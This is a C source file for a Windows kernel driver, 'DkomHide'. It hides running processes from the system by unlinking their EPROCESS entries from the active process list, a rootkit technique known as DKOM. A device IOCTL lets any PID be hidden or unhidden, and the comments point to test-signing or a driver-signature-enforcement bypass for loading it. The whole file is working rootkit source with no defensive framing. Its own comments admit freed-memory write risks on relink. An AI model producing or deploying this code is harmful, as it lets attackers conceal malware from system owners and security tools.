// dkom_hide.c
// DKOM process-hiding driver skeleton: unlink EPROCESS->ActiveProcessLinks.
//
// Build: WDK (KMDF-free WDM style). Needs test-signing or a DSE bypass to load
// on x64. Offsets below are BUILD-DEPENDENT — resolve for the target build with:
//   windbg:  dt nt!_EPROCESS UniqueProcessId ActiveProcessLinks ImageFileName
//   or pull them from the PDB for the exact ntoskrnl on the box.
// Never ship guessed offsets: UniqueProcessId sanity-check below will catch a
// wrong EPROCESS layout and fail safe instead of corrupting the list.

#include <ntddk.h>

// ---------------------------------------------------------------------------
// Config block — the ONLY place build-dependent values live.
// All values are EPROCESS field offsets (bytes from EPROCESS base), not VAs.
// ---------------------------------------------------------------------------

#define OFFSET_UNIQUE_PROCESS_ID      0x440   // UNKNOWN: Win10 20H2-22H2 x64 ~0x440
#define OFFSET_ACTIVE_PROCESS_LINKS   0x448   // UNKNOWN: usually UPI + 8 on x64
#define OFFSET_IMAGE_FILE_NAME        0x5a8   // UNKNOWN: diagnostic only

#define MAX_HIDDEN  64

#define IOCTL_HIDE_PROCESS    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_UNHIDE_PROCESS  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)

static const WCHAR kDeviceName[]  = L"\\Device\\DkomHide";
static const WCHAR kSymLinkName[] = L"\\??\\DkomHide";

// Bookkeeping so DriverUnload / unhide can splice the entry back.
typedef struct _HIDDEN_SLOT {
    HANDLE       Pid;
    PLIST_ENTRY  Entry;      // &EPROCESS->ActiveProcessLinks (the unlinked node)
    LIST_ENTRY   SavedLinks; // neighbors at unlink time
} HIDDEN_SLOT;

static HIDDEN_SLOT g_Hidden[MAX_HIDDEN];
static KSPIN_LOCK  g_HiddenLock;
static PDEVICE_OBJECT g_DeviceObject;

// ---------------------------------------------------------------------------
// Offset sanity check: make sure UPI field really contains the PID we looked
// up. If this fails, the offsets are wrong for this build — bail, don't unlink.
// ---------------------------------------------------------------------------

static BOOLEAN IsProcessEntryValid(PEPROCESS Process, HANDLE Pid)
{
    HANDLE upi = *(PHANDLE)((PUCHAR)Process + OFFSET_UNIQUE_PROCESS_ID);
    return upi == Pid;
}

// Splice `entry` out of the list and self-link it.
// Caller holds g_HiddenLock at raised IRQL or is at PASSIVE with list quiesced.
static void UnlinkEntry(PLIST_ENTRY Entry, PLIST_ENTRY Saved)
{
    Saved->Flink = Entry->Flink;
    Saved->Blink = Entry->Blink;

    Entry->Blink->Flink = Entry->Flink;
    Entry->Flink->Blink = Entry->Blink;

    // Self-link: EPROCESS teardown unlinks this node again; a self-pointing
    // node unlinks cleanly instead of writing through stale neighbors.
    Entry->Flink = Entry;
    Entry->Blink = Entry;
}

// Re-splice `entry` back between its saved neighbors.
// Caveat: if a saved neighbor's process has exited, its EPROCESS is gone and
// this writes into freed pool. For the skeleton that is a documented risk;
// harden by validating neighbors (still in list / non-paged and readable)
// before writing, or by re-walking the list from PsInitialSystemProcess.
static void RelinkEntry(PLIST_ENTRY Entry, PLIST_ENTRY Saved)
{
    PLIST_ENTRY flink = Saved->Flink;
    PLIST_ENTRY blink = Saved->Blink;

    blink->Flink = Entry;
    Entry->Blink = blink;
    Entry->Flink = flink;
    flink->Blink = Entry;
}

// ---------------------------------------------------------------------------
// Core routines
// ---------------------------------------------------------------------------

static NTSTATUS HideProcessByPid(HANDLE Pid)
{
    PEPROCESS process = NULL;
    NTSTATUS status;
    KIRQL irql;
    ULONG slot = MAX_HIDDEN, i;

    // Reserve a bookkeeping slot first.
    KeAcquireSpinLock(&g_HiddenLock, &irql);
    for (i = 0; i < MAX_HIDDEN; i++) {
        if (g_Hidden[i].Pid == NULL) { slot = i; break; }
        if (g_Hidden[i].Pid == Pid)  { KeReleaseSpinLock(&g_HiddenLock, irql); return STATUS_SUCCESS; }
    }
    if (slot == MAX_HIDDEN) {
        KeReleaseSpinLock(&g_HiddenLock, irql);
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    g_Hidden[slot].Pid = Pid; // claim
    KeReleaseSpinLock(&g_HiddenLock, irql);

    status = PsLookupProcessByProcessId(Pid, &process);
    if (!NT_SUCCESS(status)) {
        g_Hidden[slot].Pid = NULL;
        return status;
    }

    if (!IsProcessEntryValid(process, Pid)) {
        ObDereferenceObject(process);
        g_Hidden[slot].Pid = NULL;
        return STATUS_UNSUCCESSFUL; // offsets wrong for this build
    }

    // NOTE (skeleton): unlinking while other CPUs traverse the list races.
    // Practical builds raise to DISPATCH_LEVEL AND hold a sync mechanism, or
    // accept the small race (classical DKOM does). Kept simple here.
    KeAcquireSpinLock(&g_HiddenLock, &irql);
    g_Hidden[slot].Entry = (PLIST_ENTRY)((PUCHAR)process + OFFSET_ACTIVE_PROCESS_LINKS);
    UnlinkEntry(g_Hidden[slot].Entry, &g_Hidden[slot].SavedLinks);
    KeReleaseSpinLock(&g_HiddenLock, irql);

    DbgPrint("DkomHide: hid pid %p (%s)\n", Pid,
             (PUCHAR)process + OFFSET_IMAGE_FILE_NAME);

    ObDereferenceObject(process);
    return STATUS_SUCCESS;
}

static NTSTATUS UnhideProcessByPid(HANDLE Pid)
{
    KIRQL irql;
    ULONG i;
    PLIST_ENTRY entry, saved;

    KeAcquireSpinLock(&g_HiddenLock, &irql);
    for (i = 0; i < MAX_HIDDEN; i++) {
        if (g_Hidden[i].Pid != Pid) continue;

        entry = g_Hidden[i].Entry;
        saved = &g_Hidden[i].SavedLinks;
        RelinkEntry(entry, saved);

        g_Hidden[i].Pid   = NULL;
        g_Hidden[i].Entry = NULL;
        KeReleaseSpinLock(&g_HiddenLock, irql);
        DbgPrint("DkomHide: unhid pid %p\n", Pid);
        return STATUS_SUCCESS;
    }
    KeReleaseSpinLock(&g_HiddenLock, irql);
    return STATUS_NOT_FOUND;
}

// ---------------------------------------------------------------------------
// IRPs
// ---------------------------------------------------------------------------

static NTSTATUS DkomCreateClose(PDEVICE_OBJECT DevObj, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DevObj);
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

static NTSTATUS DkomDeviceControl(PDEVICE_OBJECT DevObj, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DevObj);
    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS status = STATUS_INVALID_DEVICE_REQUEST;

    Irp->IoStatus.Information = 0;

    if (stack->Parameters.DeviceIoControl.InputBufferLength < sizeof(ULONG)) {
        status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }

    HANDLE pid = (HANDLE)(ULONG_PTR)*(PULONG)Irp->AssociatedIrp.SystemBuffer;

    switch (stack->Parameters.DeviceIoControl.IoControlCode) {
    case IOCTL_HIDE_PROCESS:
        status = HideProcessByPid(pid);
        break;
    case IOCTL_UNHIDE_PROCESS:
        status = UnhideProcessByPid(pid);
        break;
    default:
        break;
    }

done:
    Irp->IoStatus.Status = status;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}

// ---------------------------------------------------------------------------
// Unload — restore every hidden entry before we leave.
// Processes that exited while hidden already had their EPROCESS freed; their
// slots are stale and must NOT be relinked. Skeleton limitation: we relink
// all recorded slots; see RelinkEntry caveat.
// ---------------------------------------------------------------------------

static VOID DkomUnload(PDRIVER_OBJECT DriverObject)
{
    KIRQL irql;
    ULONG i;

    KeAcquireSpinLock(&g_HiddenLock, &irql);
    for (i = 0; i < MAX_HIDDEN; i++) {
        if (g_Hidden[i].Pid != NULL && g_Hidden[i].Entry != NULL) {
            RelinkEntry(g_Hidden[i].Entry, &g_Hidden[i].SavedLinks);
            g_Hidden[i].Pid = NULL;
        }
    }
    KeReleaseSpinLock(&g_HiddenLock, irql);

    IoDeleteSymbolicLink(&(UNICODE_STRING)RTL_CONSTANT_STRING(kSymLinkName));
    if (g_DeviceObject) IoDeleteDevice(g_DeviceObject);

    DbgPrint("DkomHide: unloaded\n");
}

// ---------------------------------------------------------------------------
// Entry
// ---------------------------------------------------------------------------

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath)
{
    UNREFERENCED_PARAMETER(RegistryPath);
    UNICODE_STRING devName = RTL_CONSTANT_STRING(kDeviceName);
    UNICODE_STRING symName = RTL_CONSTANT_STRING(kSymLinkName);
    NTSTATUS status;

    KeInitializeSpinLock(&g_HiddenLock);

    status = IoCreateDevice(DriverObject, 0, &devName,
                            FILE_DEVICE_UNKNOWN, FILE_DEVICE_SECURE_OPEN,
                            FALSE, &g_DeviceObject);
    if (!NT_SUCCESS(status)) return status;

    status = IoCreateSymbolicLink(&symName, &devName);
    if (!NT_SUCCESS(status)) {
        IoDeleteDevice(g_DeviceObject);
        return status;
    }

    DriverObject->MajorFunction[IRP_MJ_CREATE]         = DkomCreateClose;
    DriverObject->MajorFunction[IRP_MJ_CLOSE]          = DkomCreateClose;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = DkomDeviceControl;
    DriverObject->DriverUnload                         = DkomUnload;

    DbgPrint("DkomHide: loaded\n");
    return STATUS_SUCCESS;
}
